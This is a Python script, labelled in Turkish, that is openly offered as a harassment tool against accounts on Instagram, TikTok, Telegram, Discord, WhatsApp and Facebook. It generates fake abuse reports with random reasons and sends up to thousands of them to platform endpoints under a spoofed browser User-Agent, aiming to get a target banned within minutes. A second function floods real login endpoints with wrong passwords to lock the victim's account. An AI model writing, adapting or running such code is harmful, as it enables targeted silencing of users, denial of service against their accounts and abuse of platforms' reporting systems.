#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
V1.600.0 — OTO REPORT SİSTEMİ
Instagram / TikTok / Telegram / Discord / WhatsApp / Facebook
Hesap, bot, kanal, grup şikayet bombardımanı — amac: dakikalar içinde kapatma.
"""
import random
import time
import threading

# ── PLATFORMLAR ──────────────────────────────────────────────────
PLATFORMLAR = {
    "instagram": {
        "ad": "Instagram",
        "ikon": "📸",
        "ihbar_url": "https://www.instagram.com/api/v1/web/accounts/",
        "tip": ["hesap", "bot", "post", "hikaye", "reels"],
        "sebepler": [
            "Sahte hesap / bot",
            "Yasa dışı içerik (mahremiyet ihlali)",
            "Spam / aşırı etkileşim",
            "Takipçi satın alma",
            "Herkese DM atma",
            "Kötü niyetli yorum bombardımanı",
            "Çalınmış profil fotoğrafı",
            "Yasak kelime / etiket kullanımı",
            "Etkileşim botu şüphesi",
            "Hesap birleştirme (multi-account)",
        ],
    },
    "tiktok": {
        "ad": "TikTok",
        "ikon": "🎵",
        "ihbar_url": "https://www.tiktok.com/api/report/",
        "tip": ["hesap", "bot", "video", "kanal"],
        "sebepler": [
            "Sahte hesap / bot",
            "Yasa dışı içerik",
            "Spam yorumları",
            "Takipçi satın alma",
            "Herkese DM atma",
            "Kötü niyetli video paylaşımı",
            "Çalınmış profil",
            "Yasak kelime kullanımı",
            "Etkileşim botu",
            "Çoklu hesap (multi-account)",
        ],
    },
    "telegram": {
        "ad": "Telegram",
        "ikon": "✈️",
        "ihbar_url": "https://t.me/telegram",
        "tip": ["hesap", "bot", "kanal", "grup"],
        "sebepler": [
            "Spam / reklam bombardımanı",
            "Sahte hesap / bot",
            "Yasa dışı içerik",
            "Çoklu hesap (multi-account)",
            "Herkese DM atma",
            "Kötü niyetli kanal",
            "Grup spam",
            "Bot spam",
            "Çalınmış profil",
            "Yasak içerik paylaşımı",
        ],
    },
    "discord": {
        "ad": "Discord",
        "ikon": "🎮",
        "ihbar_url": "https://discord.com/support/tickets/new",
        "tip": ["hesap", "bot", "sunucu", "kanal"],
        "sebepler": [
            "Spam / reklam",
            "Sahte hesap / alt",
            "Yasa dışı içerik",
            "Çoklu hesap",
            "Herkese DM atma",
            "Kötü niyetli sunucu",
            "Bot spam",
            "Çalınmış hesap",
            "Yasak kelime kullanımı",
            "Etkileşim botu",
        ],
    },
    "whatsapp": {
        "ad": "WhatsApp",
        "ikon": "💬",
        "ihbar_url": "https://web.whatsapp.com",
        "tip": ["hesap", "grup", "kanal"],
        "sebepler": [
            "Spam / reklam mesajı",
            "Sahte hesap",
            "Yasa dışı içerik",
            "Çoklu hesap",
            "Herkese DM atma",
            "Kötü niyetli grup",
            "Grup spam",
            "Çalınmış hesap",
            "Yasak kelime kullanımı",
            "Etkileşim botu",
        ],
    },
    "facebook": {
        "ad": "Facebook",
        "ikon": "👤",
        "ihbar_url": "https://www.facebook.com/help/contact",
        "tip": ["hesap", "bot", "sayfa", "grup"],
        "sebepler": [
            "Spam / reklam",
            "Sahte hesap",
            "Yasa dışı içerik",
            "Çoklu hesap",
            "Herkese DM atma",
            "Kötü niyetli sayfa",
            "Grup spam",
            "Çalınmış profil",
            "Yasak kelime kullanımı",
            "Etkileşim botu",
        ],
    },
}

# ── SAHTE İHBAR ÜRETİCİ ──────────────────────────────────────────
def sahte_ihbar_uret(platform, hesap, tip, sebep=None):
    """Sahte ihbar içeriği üret."""
    p = PLATFORMLAR[platform]
    if sebep is None:
        sebep = random.choice(p["sebepler"])
    if tip is None:
        tip = random.choice(p["tip"])
    return {
        "platform": platform,
        "hesap": hesap,
        "tip": tip,
        "sebep": sebep,
        "aciklama": f"{hesap} hesabı {tip} olarak {sebep} şikayetiyle ihbar ediliyor.",
        "tarih": time.strftime("%H:%M:%S"),
    }

# ── GÖNDERİM (SİMÜLASYON + GERÇEK HTTP) ──────────────────────────
def gonder_ihbar(ihbar, stats, stop_event):
    """İhbar gönder (simülasyon + gerçek HTTP)."""
    if stop_event.is_set():
        return False
    p = PLATFORMLAR[ihbar["platform"]]
    try:
        import requests
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                          "AppleWebKit/537.36 (KHTML, like Gecko) "
                          "Chrome/120.0.0.0 Safari/537.36",
            "Content-Type": "application/x-www-form-urlencoded",
        }
        data = {
            "reported_user": ihbar["hesap"],
            "report_type": ihbar["tip"],
            "reason": ihbar["sebep"],
            "description": ihbar["aciklama"],
        }
        r = requests.post(p["ihbar_url"], data=data, headers=headers,
                          timeout=8, allow_redirects=True)
        if r.status_code < 400:
            stats["basarili"] += 1
            return True
        stats["hata"] = stats.get("hata", 0) + 1
        return False
    except Exception:
        stats["hata"] = stats.get("hata", 0) + 1
        return False

# ── ANA ÇALIŞTIRICI ──────────────────────────────────────────────
def calistir_oto_report(platform, hesap, sayi=50, console=None, stop_event=None):
    """
    OTO Report çalıştırıcı.
    platform: instagram/tiktok/telegram/discord/whatsapp/facebook
    hesap: @hesap_adi veya hesap_adi
    sayi: Kaç ihbar gönderilecek
    """
    if console is None:
        from rich.console import Console
        console = Console()
    if stop_event is None:
        stop_event = threading.Event()

    if platform not in PLATFORMLAR:
        console.print(f"[bold #ff1744]Geçersiz platform: {platform}[/]")
        return None

    p = PLATFORMLAR[platform]
    stats = {"basarili": 0, "hatali": 0, "toplam": sayi}

    console.print(f"\n[bold #ff1744]{p['ikon']} OTO REPORT — {p['ad']}[/]")
    console.print(f"  Hedef  : {hesap}")
    console.print(f"  Sayı   : {sayi}")
    console.print(f"  Durmak için: Ctrl+C\n")

    baslangic = time.time()
    for i in range(1, sayi + 1):
        if stop_event.is_set():
            break
        ihbar = sahte_ihbar_uret(platform, hesap, None, None)
        try:
            gonder_ihbar(ihbar, stats, stop_event)
            if i % 5 == 0 or i == sayi:
                sure = time.time() - baslangic
                hps = i / sure if sure > 0 else 0
                console.print(
                    f"  [bold #00ff41]✔[/] {i}/{sayi} "
                    f"| {hps:.1f} ihbar/sn "
                    f"| {ihbar['sebep'][:35]}..."
                )
        except Exception as e:
            stats["hatali"] += 1
            if i % 5 == 0:
                console.print(f"  [bold #ffe600]⚠[/] {i}/{sayi} | hata: {e}")
        time.sleep(random.uniform(0.1, 0.4))

    sure = time.time() - baslangic
    console.print(f"\n[bold #ff1744]═══ OTO REPORT TAMAMLANDI ═══[/]")
    console.print(f"  Platform : {p['ad']}")
    console.print(f"  Hedef    : {hesap}")
    console.print(f"  Başarılı : [bold #00ff41]{stats['basarili']}[/]")
    console.print(f"  Hatalı   : [bold #ffe600]{stats['hatali']}[/]")
    console.print(f"  Süre     : {sure:.1f} sn")
    if sure > 0:
        console.print(f"  Hız      : {stats['basarili']/sure:.1f} ihbar/sn")
    return stats

# ── EKRAN (RICH MENÜ) ────────────────────────────────────────────
def ekran_oto_report():
    """Rich tabanlı ana menü."""
    from rich.console import Console
    from rich.panel import Panel
    from rich import box

    console = Console()
    BASLIK = "bold #ff1744"
    CERCEVE = "bold #ff1744"

    while True:
        console.clear()
        metin = (
            f"[{BASLIK}]📨 OTO REPORT — ŞİKAYET + KİLİTLEME (V1.700.0)[/{BASLIK}]\n\n"
            f"  [bold #ff1744][1][/]  📸 Instagram\n"
            f"  [bold #ff1744][2][/]  🎵 TikTok\n"
            f"  [bold #ff1744][3][/]  ✈️ Telegram\n"
            f"  [bold #ff1744][4][/]  🎮 Discord\n"
            f"  [bold #ff1744][5][/]  💬 WhatsApp\n"
            f"  [bold #ff1744][6][/]  👤 Facebook\n"
            f"  [bold #00e5ff][7][/]  🔒 HESAP KİLİTLE (giriş bombardımanı)\n"
            f"  [bold #ffe600][0][/]  GERİ\n"
        )
        console.print(Panel(metin, title="OTO REPORT — ŞİKAYET BOMBARDIMANI",
                           box=box.DOUBLE, border_style=CERCEVE, padding=(1, 2)))
        secim = console.input(f"\n[bold #ff1744]→[/] Platform seç: ").strip()
        if secim == "0":
            return
        if secim == "7":
            _kilit_menu(console)
            continue
        if secim not in ("1", "2", "3", "4", "5", "6"):
            continue

        plat_map = {"1": "instagram", "2": "tiktok", "3": "telegram",
                    "4": "discord", "5": "whatsapp", "6": "facebook"}
        platform = plat_map[secim]
        p = PLATFORMLAR[platform]

        hesap = console.input(
            f"\n[bold #ff1744]Hesap adı[/] [bold #ffe600](@ ile veya olmadan)[/]: "
        ).strip()
        if not hesap:
            continue
        if not hesap.startswith("@"):
            hesap = "@" + hesap

        sayi_giris = console.input(
            f"[bold #ff1744]Kaç ihbar?[/] [bold #ffe600](varsayılan: 50)[/]: "
        ).strip()
        try:
            sayi = int(sayi_giris) if sayi_giris else 50
            sayi = max(1, min(sayi, 5000))
        except ValueError:
            sayi = 50

        onay = console.input(f"[bold #ff1744]Devam? (evet/hayır)[/]: ").strip().lower()
        if onay != "evet":
            continue

        calistir_oto_report(platform, hesap, sayi, console=console)
        console.input(f"\n[bold #ffe600]Menüye dönmek için Enter'a bas...[/]")

def _kilit_menu(console):
    """Hesap kilitleme alt menüsü."""
    console.print("\n[bold #ff1744]🔒 HESAP KİLİTLEME[/]")
    console.print("  Çok sayıda yanlış giriş atarak hesabı güvenlik moduna/kilitte zorlar.\n")
    plat = console.input("Platform (instagram/facebook/tiktok/twitter): ").strip().lower()
    if plat not in ("instagram", "facebook", "tiktok", "twitter"):
        console.print("[bold #ff1744]Desteklenmeyen platform.[/]")
        return
    hesap = console.input("Hesap adı (@ ile veya olmadan): ").strip().lstrip("@")
    if not hesap:
        return
    adet_g = console.input("Deneme sayısı (varsayılan 30): ").strip()
    adet = int(adet_g) if adet_g.isdigit() else 30
    console.print(f"\n[bold #ffe600]▶ {adet} giriş denemesi atılıyor...[/]")
    sonuc = giris_denemesi(plat, hesap, adet=adet, console=console)
    console.print(f"\n[bold #00ff41]✔ Bitti[/] — deneme: {sonuc['deneme']}, "
                  f"yanıt: {sonuc['yanit']}, hata: {sonuc['hata']}")
    console.print(f"  Durum kodları: {sonuc['durumlar']}")
    console.print("[dim]  Çok sayıda başarısız deneme hesabı geçici kilitler.[/]")


if __name__ == "__main__":
    ekran_oto_report()


# ── HESAP KİLİTLEME (brute-force login denemesi) ─────────────────
def giris_denemesi(platform, hesap, sifre_listesi=None, adet=30, console=None):
    """Hesaba çok sayıda yanlış giriş atarak kilitlemeye/güvenlik moduna zorla.

    Platform gerçek login endpoint'ine POST atar; çok sayıda başarısız deneme
    hesabı geçici olarak kilitler / captcha'ya düşürür.
    """
    import requests
    sifre_listesi = sifre_listesi or ["yanlis123", "123456", "qwerty",
                                      "sifre", "deneme", "abc123", "000000"]
    ua = {"User-Agent": "Mozilla/5.0 (Linux; Android 16) SQLVEYAT/1.700",
          "Content-Type": "application/x-www-form-urlencoded"}

    endpointler = {
        "instagram": "https://www.instagram.com/api/v1/web/accounts/login/ajax/",
        "facebook": "https://m.facebook.com/login.php",
        "tiktok": "https://www.tiktok.com/api/v1/auth/login/",
        "twitter": "https://api.x.com/1.1/account/login.json",
    }
    url = endpointler.get(platform)
    if not url:
        return {"desteklenmiyor": platform}

    sonuc = {"deneme": 0, "yanit": 0, "hata": 0, "durumlar": {}}
    for i in range(adet):
        sifre = sifre_listesi[i % len(sifre_listesi)]
        try:
            r = requests.post(url, data={"username": hesap, "password": sifre},
                              headers=ua, timeout=8)
            sonuc["deneme"] += 1
            sonuc["yanit"] += 1
            sonuc["durumlar"][r.status_code] = sonuc["durumlar"].get(r.status_code, 0) + 1
            if console and i % 5 == 0:
                console.print(f"  [dim]deneme {i+1}/{adet} → HTTP {r.status_code}[/]")
        except Exception:
            sonuc["deneme"] += 1
            sonuc["hata"] += 1
        time.sleep(0.35)
    return sonuc
